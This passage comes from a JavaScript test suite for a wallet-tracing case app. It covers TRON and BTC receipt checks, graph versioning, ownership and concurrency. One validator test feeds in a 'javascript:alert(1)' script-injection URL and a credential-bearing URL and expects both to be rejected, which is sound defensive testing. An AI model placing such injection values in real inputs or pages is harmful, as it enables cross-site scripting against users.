  const [saved]=db.versions[2].document.tronReceipts;
  assert.deepEqual(saved.indexes,[1]);
  assert.equal(JSON.parse(saved.raw).id,txId);
  assert.equal(saved.block,77);
  db.cases[0].closed=true;
  assert.equal((await attach(3,another)).status,409);
  assert.equal(hits,2);
});

test('disputed event review verifies the exact saved log and preserves immutable decisions without a new check', async () => {
  const db = mockDatabase(), txId = 'e'.repeat(64);
  const { default: bs58 } = require('bs58');
  const topic = address => Buffer.from(bs58.decode(address)).subarray(1,21).toString('hex').padStart(64,'0');
  const log = { address:'a614f803b6fd780986a42c78ec9c7f77e6ded13c',
    topics:['ddf252ad1be2c89b69c2b068fc378daa952ba7f163c4a11628f55a4df523b3ef',topic(party),topic(tron)], data:'4'.padStart(64,'0') };
  let receipt = '{}', calls = 0;
  const app = loadApp(db, { fetchSolidReceipt: async () => { calls++; return receipt; } });
  await send(app.collection.POST, { method:'POST', body:{id,title:'Review'} });
  const base = (await (await send(app.detail.GET)).json()).document;
  const graph = { nodes:[], edges:[], width:500, height:350, tronTransferConflicts:[{ txId, eventIndex:1,
    observations:['4','6'].map(amountUnits => ({ source:'account_history',amountUnits,from:party,to:tron })) }] };
  await db.storageClient().rpc('commit_wallet_case',{p_owner:'alice',p_case:id,p_base:1,p_document:{
    ...base,snapshots:[{id:checkId,chain:'tron',address:tron,checkedAt:stamp,graph}]}});
  const review = (baseVersion, mode, extra={}, owner='alice') => send(app.transferReview.POST, {
    method:'POST',owner,body:{baseVersion,txId,eventIndex:1,mode,note:'Reason',...extra} });
  assert.equal((await review(2,'verify',{},'bob')).status,404);
  assert.equal((await review(2,'verify',{note:' '})).status,400);
  assert.equal((await review(2,'verify',{eventIndex:0})).status,404);
  assert.equal((await review(2,'follow_up')).status,200);
  assert.equal((await review(2,'follow_up')).status,200);
  assert.equal((await review(2,'verify')).status,409);
  assert.equal(calls,0);
  assert.equal((await review(3,'verify')).status,503);
  const solid = {id:txId,receipt:{result:'SUCCESS'},blockNumber:77,blockTimeStamp:Date.parse(stamp)};
  receipt = JSON.stringify({...solid,log:[log]});
  assert.equal((await review(3,'verify')).status,422);
  receipt = JSON.stringify({...solid,log:[{},log]});
  const saved = await review(3,'verify');
  assert.equal(saved.status,200);
  const [decision] = (await saved.json()).document.transferDecisions;
  assert.equal(decision.match.block,77);
  assert.equal(decision.match.observation.amountUnits,'4');
  assert.equal(decision.version,4);
  assert.equal(db.versions[3].document.eventReceiptSources[txId],receipt);
  assert.equal(decision.match.receiptHash,require('node:crypto').createHash('sha256').update(receipt).digest('hex'));
  assert.equal((await review(3,'verify')).status,200);
  assert.equal(db.versions.length,4);
  assert.equal((await (await send(app.detail.GET,{version:3})).json()).document.transferDecisions[0].mode,'follow_up');
  assert.equal((await review(4,'verify',{note:'Checked again from the saved source.'})).status,200);
  assert.equal((await review(5,'follow_up')).status,200);
  assert.deepEqual(db.versions.at(-1).document.eventReceiptSources,{});
  assert.equal(db.versions[3].document.eventReceiptSources[txId],receipt);
  db.cases[0].closed=true;
  assert.equal((await review(6,'follow_up')).status,409);
  assert.equal(calls,3);
});

test('batch receipt review saves mixed outcomes atomically and replays the requested historical version', async () => {
  const db = mockDatabase();
  const hashes = ['a', 'b', 'c', 'd', 'e'].map(c => c.repeat(64));
  const { default: bs58 } = require('bs58');
  const topicAddress = value => Buffer.from(bs58.decode(value)).subarray(1, 21).toString('hex').padStart(64, '0');
  const calls = [];
  let rateLimited = true;
  const app = loadApp(db, { fetchSolidReceipt: async (hash, signal) => {
    assert.ok(signal instanceof AbortSignal);
    calls.push(hash);
    if (rateLimited && hash === hashes[3]) throw new Error('TronGrid 429 /test');
    if (rateLimited && hash === hashes[2]) return '{}';
    return JSON.stringify({ id: hash, blockNumber: 5, blockTimeStamp: Date.parse(stamp), receipt: { result: 'SUCCESS' },
      log: [{ address: 'a614f803b6fd780986a42c78ec9c7f77e6ded13c',
        topics: ['ddf252ad1be2c89b69c2b068fc378daa952ba7f163c4a11628f55a4df523b3ef', topicAddress(party), topicAddress(tron)],
        data: (hash === hashes[1] ? 'b' : '1').padStart(64, '0') }] });
  }});
  await send(app.collection.POST, { method: 'POST', body: { id, title: 'Batch' } });
  const { document } = await (await send(app.detail.GET)).json();
  const check = { id: checkId, chain: 'tron', address: tron, evidence: hashes.map(txId => ({
    txId, asset: 'USDT', from: [party], to: [tron], direction: 'incoming', timestamp: Date.parse(stamp),
    amountUnits: '1', amount: 0.000001, eventIndex: 0,
  })) };
  await db.storageClient().rpc('commit_wallet_case', { p_owner: 'alice', p_case: id, p_base: 1, p_document: { ...document, deepChecks: [check] } });
  const op = crypto.randomUUID();
  const request = (txIds, baseVersion = 2, operationId = op, owner = 'alice') => app.receipts.POST(new Request('https://wallet.example/receipts', {
    method: 'POST', headers: { authorization: owner }, body: JSON.stringify({ runId: checkId, baseVersion, txIds, operationId }),
  }), { params: Promise.resolve({ id }) });
  assert.equal((await request(Array.from({ length: 9 }, (_, i) => i.toString(16).repeat(64)))).status, 400);
  assert.equal((await request([hashes[0], hashes[0]])).status, 400);
  assert.equal((await request([hashes[0], 'f'.repeat(64)])).status, 404);
  assert.equal((await request(hashes, 2, op, 'bob')).status, 404);
  assert.equal(calls.length, 0);
  const first = await (await request(hashes)).json();
  assert.deepEqual(first.batch.results.map(r => r.status), ['matched', 'mismatch', 'unavailable', 'unavailable', 'deferred']);
  assert.deepEqual(calls, hashes.slice(0, 4));
  assert.equal(db.versions.length, 3);
  assert.equal(db.versions[1].document.receiptReviews, undefined);
  assert.equal(db.versions[2].document.tronReceipts.length, 1);
  rateLimited = false;
  const retry = await (await request([hashes[0], ...hashes.slice(2)], 3, crypto.randomUUID())).json();
  assert.deepEqual(retry.batch.results.map(r => r.status), ['saved', 'matched', 'matched', 'matched']);
  assert.equal(retry.version, 4);
  assert.deepEqual(await (await request(hashes)).json(), first);
  assert.equal((await request(hashes.slice(1))).status, 409);
  assert.deepEqual(calls, [...hashes.slice(0, 4), ...hashes.slice(2)]);
});

test('saved TRON destinations preserve exact USDT and distinguish events sharing a transaction', () => {
  const { savedFundSources } = loadApp(mockDatabase()).fundSources;
  const tx = { txId: 'a'.repeat(64), asset: 'USDT', amount: 1, amountUnits: '1000001',
    attribution: 'direct', direction: 'outgoing', from: [tron], to: ['recipient'], eventIndex: 0 };
  const report = { address: tron, chain: 'tron', counterparties: [{ address: 'recipient', serviceLabels: ['Example'] }],
    evidence: [tx, tx, { ...tx, eventIndex: 1 }, { ...tx, eventIndex: 2, to: [] }, { ...tx, direction: 'incoming' }] };
  const view = savedFundSources(report, 'outgoing');
  assert.equal(view.total, 3000003n);
  assert.deepEqual(view.groups.map(g => [g.kind, g.units]), [['service', 2000002n], ['unattributed', 1000001n]]);
  assert.equal(view.groups[0].rows[0].transactions.get(tx.txId).units, 2000002n);
});

test('BTC destinations reconcile net debits, multiple outputs, joint spending and fee residuals', () => {
  const { savedFundSources } = loadApp(mockDatabase()).fundSources;
  const leg = (to, sats) => ({ from: btc, to, amount: sats / 1e8 });
  const tx = { txId: 'a'.repeat(64), asset: 'BTC', amount: 0.001, attribution: 'utxo', direction: 'outgoing',
    from: [btc], to: [btc, 'x', 'y'], transfers: [leg(btc, 4100), leg('x', 20000), leg('x', 20000), leg('y', 59500)] };
  const view = savedFundSources({ chain: 'bitcoin', address: btc,
    evidence: [tx, tx, { ...tx, txId: 'b'.repeat(64), from: [btc, 'joint'] },
      { ...tx, txId: 'c'.repeat(64), transfers: [leg('x', 110000)] },
      { ...tx, txId: 'd'.repeat(64), transfers: undefined }] }, 'outgoing');
  assert.equal(view.total, 400000n);
  assert.deepEqual(view.groups.flatMap(g => g.rows.map(r => [r.address, r.units])),
    [[null, 300500n], ['y', 59500n], ['x', 40000n]]);
  assert.equal(view.groups[0].rows[0].transactions.get(tx.txId).units, 500n);
  assert.deepEqual(savedFundSources({ address: btc, chain: 'bitcoin' }, 'outgoing').groups, []);
});

test('lost graph save acknowledgement and concurrent retries confirm the same owned version', async () => {
  for (const address of [tron, btc]) {
    const db = mockDatabase();
    const app = loadApp(db);
    await send(app.collection.POST, { method: 'POST', body: { id, title: 'Start', addresses: [address] } });
    const put = (body, owner) => send(app.detail.PUT, { method: 'PUT', body, owner });
    const edit = { baseVersion: 1, attemptId: checkId, title: 'Working graph', notes: 'Verified',
      addresses: [address], positions: { ['a:' + address]: { x: 410, y: 290 } } };
    const first = await Promise.all([put(edit), put(edit)]);
    assert.deepEqual(first.map(r => r.status), [200, 200]);
    assert.equal(db.versions.length, 2);
    const retry = await put({ ...edit, positions: { ['a:' + address]: { y: 290, x: 410 } } });
    assert.equal((await retry.json()).confirmedVersion, 2);
    assert.equal((await put({ ...edit, notes: 'Changed after timeout' })).status, 409);
    assert.equal((await put({ ...edit, attemptId: id })).status, 409);
    assert.equal((await put(edit, 'bob')).status, 404);
    assert.equal((await put({ ...edit, attemptId: undefined, baseVersion: 2, notes: 'Saved from another tab' })).status, 200);
    const later = await (await put(edit)).json();
    assert.equal(later.confirmedVersion, 2);
    assert.equal(later.version, 3);
    assert.equal(later.document.notes, 'Saved from another tab');
    assert.equal(db.versions.length, 3);
  }
});

test('graph library joins the displayed revision to its own timestamp', async () => {
  const earlier = '2026-11-25T01:00:00Z';
  const document = { title: 'Name at review', addresses: [{ address: btc, chain: 'bitcoin' }], positions: {}, snapshots: [], notes: '' };
  const db = mockDatabase({ graphVersionMatches: [{ id, title: document.title, current_version: 4, updated_at: earlier,
    matched_version: 2, matched_chains: ['bitcoin'], document }] });
  const app = loadApp(db);
  const response = await app.graphLibrary.GET(new Request('https://wallet.example/api/graphs?q=' + btc, { headers: { authorization: 'alice' } }));
  const [found] = (await response.json()).graphs;
  assert.equal(found.updated_at, earlier);
  assert.equal(found.title, document.title);
  assert.equal(found.match.version, 2);
  assert.equal('review' in found, false);
});

test('graph overview counts all owned nonarchived graphs, independently of the list page and search', async () => {
  const db = mockDatabase();
  const app = loadApp(db);
  const now = Date.now();
  const seed = (i, age, owner = 'alice', archived = false) => ({
    id: String(i).padStart(3, '0'), title: 'Case ' + i, current_version: 1 + i,
    owner_id: owner, archived, updated_at: new Date(now - age).toISOString(),
  });
  const week = 7 * 86400000;
  for (let i = 0; i < 24; i++) db.cases.push(seed(i, i < 2 ? 3000 : week + 3000));
  db.cases.push(seed(24, week - 60000), seed(25, 0, 'bob'), seed(26, 0, 'alice', true));
  const get = (owner, query = '') => app.graphOverview.GET(new Request('https://wallet.example/api/graphs/overview' + query,
    { headers: owner ? { authorization: owner } : {} }));
  const reply = await get('alice', '?owner=bob&q=Missing&page=9');
  assert.equal(reply.status, 200);
  assert.match(reply.headers.get('Cache-Control'), /private.*no-store/);
  const { total, recent, latest } = await reply.json();
  assert.deepEqual([total, recent, latest.id, latest.current_version], [25, 3, '000', 1]);
  assert.deepEqual(Object.keys(latest).sort(), ['current_version','id','title','updated_at']);
  assert.deepEqual(await (await get('nobody')).json(), { total: 0, recent: 0, latest: null });
  assert.equal((await get()).status, 401);
});

test('graph expansion reuses retained evidence and allows another attempt after a provider error', () => {
  const { caseBranchAction } = loadApp(mockDatabase());
  for (const [chain, address] of [['tron', tron], ['bitcoin', btc]]) {
    const root = { chain, address };
    const empty = { addresses: [root], snapshots: [] };
    assert.equal(caseBranchAction(empty, address), 'load');
    assert.equal(caseBranchAction({ ...empty, snapshots: [root] }, address), undefined);
    assert.equal(caseBranchAction({ addresses: [], snapshots: [root] }, address), 'show');
    const report = { ...root, facts: { historyStatus: 'checked' } };
    assert.equal(caseBranchAction({ ...empty, deepChecks: [report] }, address), undefined);
    assert.equal(caseBranchAction({ addresses: [], snapshots: [], deepChecks: [report] }, address), 'show');
    const failed = { ...root, facts: { historyStatus: 'error' } };
    assert.equal(caseBranchAction({ ...empty, deepChecks: [failed] }, address), 'load');
    if (chain === 'tron') {
      const retained = { ...failed, nativeTrxHistory: { transfers: [{ txId: '1'.repeat(64) }] } };
      assert.equal(caseBranchAction({ ...empty, deepChecks: [retained] }, address), undefined);
    }
    failed.facts.indexedHistory = { updatedAt: stamp };
    assert.equal(caseBranchAction({ ...empty, deepChecks: [failed] }, address), undefined);
  }
});

test('case connection search uses distinct placed addresses on the same chain and skips saved checks', () => {
  const {caseAddressConnections} = loadApp(mockDatabase());
  const rows = [{address:tron,chain:'tron'},{address:party,chain:'tron'},{address:btc,chain:'bitcoin'}];
  const snapshots = [{address:tron},{address:'removed'}];
  const transfer = (from,to,kind='transfer') => ({ source:'a:'+from,target:'a:'+to,kind });
  const direct = transfer(party,tron);
  const graph = {edges:[direct,transfer(tron,tron),transfer(tron,btc),transfer(tron,'other'),transfer(party,tron,'owner')]};
  const query = deepChecks => caseAddressConnections({addresses:rows,snapshots,deepChecks},graph);
  assert.deepEqual(query([]), {connections:[direct],missing:[rows[1]],paired:2,capacity:11});
  assert.deepEqual(query([{address:party,facts:{historyStatus:'checked'}}]).missing,[]);
  assert.deepEqual(query([{address:party,facts:{historyStatus:'error'}}]).missing,[rows[1]]);
  assert.deepEqual(caseAddressConnections({addresses:[rows[0],rows[2]],snapshots:[]},graph).missing,[]);
});

test('engine 27: an old case version with a risk profile (case-risk-v2) still opens and keeps it; the browser can no longer set one', async () => {
  for (const address of [tron, btc]) {
    const db = mockDatabase();
    const app = loadApp(db);
    const chain = address === tron ? 'tron' : 'bitcoin';
    const riskProfile = { version: 'case-risk-v2', parameters: { ofacWeight: 90, direct: 1, intermediary: 0.25, medium: 22, high: 70, critical: 90 } };
    const initial = { title: 'Risk profile', notes: '', addresses: [{ address, chain }], snapshots: [], positions: {}, riskProfile,
      deepChecks: [{ id: checkId, address, chain, score: 64, level: 'medium', verdict: 'review', flags: [], counterparties: [] }] };
    await db.storageClient().rpc('commit_wallet_case', { p_owner: 'alice', p_case: id, p_base: 0, p_document: initial });
    const put = body => send(app.detail.PUT, { method: 'PUT', owner: 'alice', body });
    const opened = await (await send(app.detail.GET, { version: 1 })).json();
    assert.deepEqual(opened.document.riskProfile, riskProfile);
    assert.equal(app.savedRiskProfile.safeParse(opened.document.riskProfile).success, true);
    assert.match(app.describeRiskParameters(riskProfile.parameters, true), /Критический от 90/);
    // A profile sent by the browser is not taken: the new version keeps the old one unchanged.
    const other = { version: 'case-risk-v1', parameters: { ofacWeight: 50, direct: 1, intermediary: 0.5, medium: 35, high: 70 } };
    const input = { baseVersion: 1, attemptId: checkId, title: initial.title, notes: 'later edit', addresses: [address], positions: {}, riskProfile: other };
    assert.equal((await put(input)).status, 200);
    const second = (await (await send(app.detail.GET, { version: 2 })).json()).document;
    assert.deepEqual(second.riskProfile, riskProfile);
    const changes = app.versionChanges.compareCaseVersions({ ...second, riskProfile: undefined }, second, 'ru');
    assert.deepEqual(changes.map(change => [change.group, change.after.link]), [['riskProfile', '#case-risk-profile']]);
    for (const gone of ['versionedRiskProfile', 'previewCaseRisk', 'caseRiskExposure', 'sameRiskParameters', 'DEFAULT_RISK_PROFILE']) {
      assert.equal(app[gone], undefined, gone);
    }
  }
});

test('merged TRON case uses exact turnover across snapshots, indexed events and a repeated path hash', () => {
  const app = loadApp(mockDatabase());
  const floor = 9007199254740992n;
  const hash = 'a'.repeat(64), other = 'b'.repeat(64);
  const units = n => ({amountUnits: String(n), amount: Number(n) / 1e6});
  const event = (index, n) => ({txId: hash, ...units(n), indexedEvents: [{index, amountUnits: String(n)}], eventCount: 1});
  const snapshot = (id, total, txs) => ({id, graph: {nodes: [], edges: [{
    id:'flow', kind:'transfer', asset:'USDT', source:'a:from', target:'a:to',
    volumeUnits: String(total), volume: Number(total) / 1e6, transactions:txs }] }});
  const first = snapshot('first',floor,[event(0,floor)]);
  const overlap = snapshot('overlap',floor+1n,[{txId:hash.toUpperCase(), ...units(floor+1n)}]);
  const extra = snapshot('extra',7n,[event(1,5n),{txId:other,...units(2n)}]);
  const path = {chain:'tron',hops:[{from:'from',to:'to',txId:other.toUpperCase(),...units(2n)}]};
  for (const snapshots of [[first,overlap,extra],[extra,first,overlap],[overlap,extra,first]]) {
    const document = {addresses:[], positions:{}, snapshots, paths:[path]};
    const before = structuredClone(document);
    const edge = app.buildCaseGraph(document).edges[0];
    assert.equal(edge.volumeUnits,String(floor+7n));
    assert.equal(edge.transactions.length,2);
    const merged = edge.transactions.find(tx=>tx.txId.toLowerCase()===hash);
    assert.equal(merged.amountUnits,String(floor+5n));
    assert.equal(merged.indexedEvents.length,2);
    assert.deepEqual(document,before);
  }
  const totalOnly = snapshot('total',floor+100n,[]);
  for (const snapshots of [[totalOnly,first,extra],[first,extra,totalOnly]]) {
    assert.equal(app.buildCaseGraph({addresses:[], positions:{}, snapshots}).edges[0].volumeUnits,String(floor+100n));
  }
});

test('case merges BTC in satoshis per direction without recounting hashes or shrinking partial history', () => {
  const app = loadApp(mockDatabase());
  const tx = (hash, amount) => ({txId:hash.repeat(64), amount});
  const edge = {id:'flow', kind:'transfer',asset:'BTC',source:'a:from',target:'a:to',volume:0.00000002,
    volumeUnits:'2',transactions:[tx('a',0.00000002)]};
  const extra = {...edge,volume:0.00000003,volumeUnits:'3',transactions:[tx('b',0.00000003)]};
  const snapshots = [{graph:{nodes:[],edges:[edge]}},{graph:{nodes:[],edges:[extra,
    {...edge,source:'a:to',target:'a:from'}]}}];
  const paths=[{chain:'bitcoin',hops:[{from:'from',to:'to',txId:'B'.repeat(64),amount:0.00000003}]}];
  const [out,incoming]=app.buildCaseGraph({addresses:[], positions:{},snapshots,paths}).edges;
  assert.equal(out.volumeUnits,'5');assert.equal(out.volume,0.00000005);
  assert.equal(incoming.volumeUnits,'2');assert.equal(out.transactions.length,2);
  snapshots.push({graph:{nodes:[],edges:[{...edge,volumeUnits:undefined,volume:0.42,transactions:[]}]}});
  assert.equal(app.buildCaseGraph({addresses:[], positions:{},snapshots,paths}).edges[0].volumeUnits,'42000000');
});

test('graph path saves the selected evidence from two owned snapshots exactly once without rerunning a check', async () => {
  for (const [chain,asset] of [['tron','USDT'],['bitcoin','BTC']]) {
    const db = mockDatabase(), app = loadApp(db);
    const [start, via, end] = chain === 'tron' ? [tron,party,'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t'] :
      [btc,'1BitcoinEaterAddressDontSendf59kuE','1CounterpartyXXXXXXXXXXXXXXXUWLpVr'];
    const addresses = [start,via,end], ids = [id,checkId];
    const hops = ids.map((_, i) => ({ from:addresses[i], to:addresses[i+1], txId:String(i+1).repeat(64),
      time:Date.parse(stamp)+i*1000, units:asset==='BTC'?'1':'1234567' }));
    const snapshots = hops.map((hop,i) => ({ id:ids[i], chain, address:hop.from, checkedAt:stamp, graph:{nodes:[],edges:[{
      id:'transfer', source:'a:'+hop.from,target:'a:'+hop.to,asset,kind:'transfer',transactions:[{txId:hop.txId,
        amount:asset==='BTC'?1e-8:1.234567,timestamp:hop.time,...(asset==='USDT'&&{amountUnits:hop.units})}],
    }]} }));
    const original = {title:'Routes',notes:'',addresses:[{chain,address:start}],positions:{},snapshots};
    db.cases.push({id,owner_id:'alice',title:original.title,current_version:1});
    db.versions.push({case_id:id,version:1,document:original,created_at:stamp});
    const body = {baseVersion:1,graphRoute:{asset,hops}};
    const post = (input,owner='alice') => send(app.paths.POST,{method:'POST',owner,body:input});
    assert.equal((await post(body,'bob')).status,404);
    for (const mutate of [{units:'2'},{time:hops[0].time+1},{txId:'f'.repeat(64)}]) {
      const modified = [{...hops[0],...mutate},hops[1]];
      assert.equal((await post({...body,graphRoute:{asset,hops:modified}})).status,404);
    }
    assert.equal((await post({...body,baseVersion:2})).status,409);
    const res=await post(body);assert.equal(res.status,200);
    const view=await res.json();assert.equal(view.version,2);
    const path=view.document.paths[0];
    assert.deepEqual(path.hops.map(h=>[h.txId,h.reportId,h.timestamp]),hops.map((h,i)=>[h.txId,ids[i],h.time]));
    assert.equal(path.chain,chain);
    assert.equal((await (await post(body)).json()).document.paths[0].id,path.id);
    assert.equal(db.versions.length,2);assert.equal(original.paths,undefined);
  }
});

test('first graph version verifies all requested paths atomically and retries the same creation', async () => {
  const end = 'T9yD14Nj9j7xAB4dbGeiX9h8unkKHxuWwb';
  const secondId = id;
  const hops = [[tron,party],[party,end]].map(([from,to],i) => ({
    from,to,txId:String(i+1).repeat(64),time:Date.parse(stamp)+1000*i,units:'1000001',
  }));
  const reports = Object.fromEntries(hops.map((leg,i) => {
    const reportId = i ? secondId : checkId;
    return [reportId,{id:reportId,address:leg.from,chain:'tron',generatedAt:stamp,score:0,level:'low',flags:[],
      sources:[],facts:{historyStatus:'checked'},counterparties:[{address:leg.to,inUsdt:0,outUsdt:1.000001,flags:[]}],
      evidence:[{asset:'USDT',txId:leg.txId,timestamp:leg.time,amount:1.000001,amountUnits:leg.units,from:[leg.from],to:[leg.to],
        attribution:'direct',transfers:[{from:leg.from,to:leg.to,amount:1.000001}]}]}];
  }));
  const db=mockDatabase(),app=loadApp(db,{checkReports:reports});
  const route={asset:'USDT',hops};
  const body={id:'c4bd34cd-cd40-4507-973c-4f21adaf888d',title:'First version',addresses:[tron,party],graph:{positions:{},snapshotIds:[checkId,secondId],routes:[route,route]}};
  const post=input=>send(app.collection.POST,{method:'POST',body:input});
  const altered={...route,hops:[hops[0],{...hops[1],time:hops[1].time+1}]};
  assert.equal((await post({...body,graph:{...body.graph,routes:[route,altered]}})).status,404);
  assert.equal(db.versions.length,0);
  const res=await post(body);assert.equal(res.status,201,await res.text());
  assert.equal((await post(body)).status,201);
  assert.equal(db.versions.length,1);
  const paths=db.versions[0].document.paths;
  assert.equal(paths.length,1);
  assert.deepEqual(paths[0].hops.map(h=>[h.txId,h.reportId]),[[hops[0].txId,checkId],[hops[1].txId,secondId]]);
  assert.equal((await post({...body,graph:{...body.graph,routes:[]}})).status,409);
});

test('case edits keep pending routes through a rebase and commit layout and verified transfers in one version', async () => {
  const db = mockDatabase(), app = loadApp(db);
  const end = 'T9yD14Nj9j7xAB4dbGeiX9h8unkKHxuWwb';
  const hops = [[tron,party],[party,end]].map(([from,to],i) => ({
    from,to,txId:String(i+1).repeat(64),time:Date.parse(stamp)+1000*i,units:'1000001',
  }));
  const route = {asset:'USDT',hops};
  const base = { title:'Graph',notes:'',positions:{},addresses:[{chain:'tron',address:tron}],snapshots:[{
    chain:'tron',address:tron,id:checkId,checkedAt:stamp,graph:{ nodes:[tron,party,end].map(address=>({
      id:'a:'+address,address,type:'wallet',label:address,x:0,y:0,risk:'none',
    })),edges:hops.map((hop,i)=>({id:'leg'+i,kind:'transfer',asset:'USDT',source:'a:'+hop.from,target:'a:'+hop.to,
      transactions:[{txId:hop.txId,timestamp:hop.time,amount:1.000001,amountUnits:hop.units}]})) },
  }] };
  db.cases.push({id,owner_id:'alice',title:base.title,current_version:1});
  db.versions.push({case_id:id,version:1,document:base,created_at:stamp});
  const position = {['a:'+tron]:{x:203,y:-105}};
  const local = {...base, positions:position,pendingRoutes:[route]};
  const put = body => send(app.detail.PUT,{method:'PUT',body});
  const edit = {baseVersion:1, title:base.title,notes:'other edit',addresses:[tron],positions:{}};
  assert.equal((await put(edit)).status,200);
  const combined = {...edit,routes:[route],positions:position,attemptId:checkId};
  assert.equal((await put(combined)).status,409);
  const latest = db.versions.at(-1).document;
  const merged = app.draftMerge.mergeCaseDraft(base,local,latest,{}).document;
  assert.deepEqual(merged.pendingRoutes,[route]);assert.deepEqual(merged.positions,position);assert.equal(merged.notes,'other edit');
  const retry = {...combined,baseVersion:2};
  const stale = {...route,hops:[{...hops[0],units:'1'},hops[1]]};
  assert.equal((await put({...retry,routes:[stale]})).status,404);assert.equal(db.versions.length,2);
  const saved = await (await put(retry)).json();assert.equal(saved.version,3);assert.deepEqual(saved.document.positions,position);
  assert.equal(saved.document.paths.length,1);assert.deepEqual(saved.document.paths[0].hops.map(h=>h.txId),hops.map(h=>h.txId));
  assert.equal(saved.document.notes,'other edit');assert.equal(saved.document.pendingRoutes,undefined);
  assert.equal((await (await put(retry)).json()).confirmedVersion,3);
  assert.equal(app.draftMerge.mergeCaseDraft(base,local,saved.document,{}).document.pendingRoutes,undefined);
  assert.equal(db.versions.length,3);assert.equal(latest.paths,undefined);assert.deepEqual(latest.positions,{});
});

test('an unconfirmed case edit survives reload with its original payload and keeps only later edits after confirmation', () => {
  const { browserDraft: drafts } = loadApp(mockDatabase());
  const base = { title:'Case', notes:'', addresses:[{ chain:'tron', address:tron }], snapshots:[], positions:{} };
  const fields = { addressText:tron, nextAddress:'', snapshotInput:'', naming:false };
  const first = drafts.captureCaseDraft({...base, notes:'first'}, base, 1, fields);
  const sent = drafts.submittedCaseEdit(first, id);
  const snapped = { ...base, notes:'first', addresses:[...base.addresses,{chain:'bitcoin',address:btc}] };
  const edited = drafts.captureCaseDraft({...base, notes:'second', positions:{selected:{x:1,y:2}}}, base, 1, fields);
  edited.submitted = sent;
  let value = null;
  const disk = { getItem:()=>value, setItem:(_key,row)=>{value=row;}, removeItem:()=>{value=null;} };
  drafts.openBrowserCaseDraft('case',{browser:disk}).write(edited);
  const restored = drafts.openBrowserCaseDraft('case',{browser:disk}).data;
  assert.deepEqual(JSON.parse(JSON.stringify(drafts.caseEditRequest(restored.submitted))),JSON.parse(JSON.stringify(drafts.caseEditRequest(sent))));
  const next = drafts.followingCaseDraft(restored, restored.submitted, snapped, 2);
  assert.equal(next.baseVersion,2);
  assert.equal(next.editable.notes,'second');
  assert.deepEqual(next.editable.positions,edited.editable.positions);
  assert.equal(next.fields.addressText,[tron,btc].join('\n'));
  assert.equal(next.submitted,undefined);
  assert.equal(drafts.followingCaseDraft(first,sent,snapped,2),undefined);
});

test('transaction mentions preserve the exact snapshot, both roles and owner across pages', async () => {
  const db = mockDatabase();
  const historyCalls = [];
  const app = loadApp(db, { historyCalls });
  for (const [chain, address] of [['tron', tron], ['bitcoin', btc]]) {
    const search = async page => (await app.addressHistory.GET(new Request(
      'https://wallet.example/api/address-history?' + new URLSearchParams({ address, page, source: 'transactions' }),
      { headers: { authorization: 'alice' } }))).json();
    const sender = chain === 'tron' ? {transfers:[{from:address,to:party}]} : {inputs:[{kind:'previous_output',address}]};
    const both = chain === 'tron' ? {transfers:[...sender.transfers,{from:party,to:address}]} : {...sender,outputs:[{address}]};
    const row = {owner_id:'alice',chain,observed_at:stamp,tx_id:'f'.repeat(64),result:{transaction:both}};
    db.transactionAnalyses.push({...row,id:'00',owner_id:'bob'}, {...row,id:'01',result:{transaction:{},screening:{address}}});
    for(let i=10;i<=40;i++)db.transactionAnalyses.push({...row,id:String(i),result:{transaction:i===10||i===40?both:sender}});
    const first=await search(0),second=await search(1);
    assert.equal(first.more,true);
    assert.equal(first.transactions.length,30);
    assert.equal(first.transactions[0].id,'10');
    assert.equal(first.transactions[1].roles.length,1);
    assert.deepEqual(first.transactions[0].roles,chain==='tron'?['sender','recipient']:['input','output']);
    assert.deepEqual(second.transactions,[{...first.transactions[0],id:'40'}]);
    assert.equal(second.more,false);
  }
  assert.deepEqual(historyCalls,[]);
});

test('case transfer USD quotes validate provenance, round in base units and survive version and import', async () => {
  const historyCalls = [];
  const app = loadApp(mockDatabase(), { historyCalls, renderer: await import('@react-pdf/renderer') });
  const base = { title: 'USD quote', notes: '', addresses: [tron, btc], positions: {} };
  const quote = { rate: '30500.123456789', units: '12345678', source: 'https://example.com/archive',
    transferAt: '2026-12-01T12:00:00.000Z', asOf: '2026-12-01T10:55:00.000Z' };
  assert.equal(app.valuation.transferUsdLabel('USDT', { ...quote, units: '1', rate: '1' }, true), '< 0,01 USD');
  const note = { id: checkId, text: 'BTC valuation', x: 40, y: 80, transfer: { asset: 'BTC', from: btc, to: '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy', txId: 'a'.repeat(64) }, usdQuote: quote };
  for (const change of [{ rate: '0.0' }, { rate: '1e3' }, { asOf: '2026-12-01T12:00:01Z' }, { asOf: '2026-11-30T23:59:59Z' },
    { source: 'javascript:alert(1)' }, { source: 'https://private:pass@example.com' }, { units: '-1' }]) {
    assert.equal(app.valuation.transferUsdQuote.safeParse({ ...quote, ...change }).success, false);
  }
  assert.equal(app.valuation.transferUsdAmount('BTC', quote), '3765.45');
  assert.equal(app.valuation.transferUsdAmount('TRX', { ...quote, units: '1000000', rate: '1.005' }), '1.01');
  assert.equal(app.valuation.transferUsdAmount('USDT', { ...quote, units: '1000000000000000000000000', rate: '0.9876' }), '987600000000000000.00');
  assert.equal((await send(app.collection.POST, { method: 'POST', body: { ...base, id, graph: { positions: {}, snapshotIds: [], annotations: [note] } } })).status, 201);
  const edit = { ...note, usdQuote: { ...quote, rate: '2.34' } };
  assert.equal((await send(app.detail.PUT, { method: 'PUT', body: { ...base, baseVersion: 1, annotations: [edit] } })).status, 200);
  for (const [i, expected] of [note, edit].entries()) {
    const view = await (await send(app.detail.GET, { version: i+1 })).json();
    assert.deepEqual(view.document.annotations, [expected]);
    const packet = await (await app.dossier.GET(new Request('https://wallet.example/api/cases/'+id+'/dossier?version='+(i+1)+'&format=json',
      { headers: { authorization: 'alice' } }), { params: Promise.resolve({ id }) })).json();
    assert.deepEqual((await app.graphImport.parseGraphImport(JSON.stringify(packet))).document.annotations, [expected]);
  }
  assert.deepEqual(historyCalls, []);
});

/* Investigation desk (wave G1, 05-app.md §г): node groups, node colours and «По времени» in the case document (CA-4),
   the size limit of a version, and expanding counterparties under the source limit (CA-5). */
const deskUuid = index => `00000000-0000-4000-8000-${String(index).padStart(12, '0')}`;
const RLO = '\u202E';

async function deskCase(options = {}) {
  const evidence = [[tron, party], [party, tron]].map(([from, to], i) => ({ txId: String(i + 4).repeat(64), asset: 'USDT', amount: 1,
    timestamp: Date.parse(stamp) + i * 86_400_000, from: [from], to: [to], attribution: 'direct', transfers: [{ from, to, amount: 1 }] }));
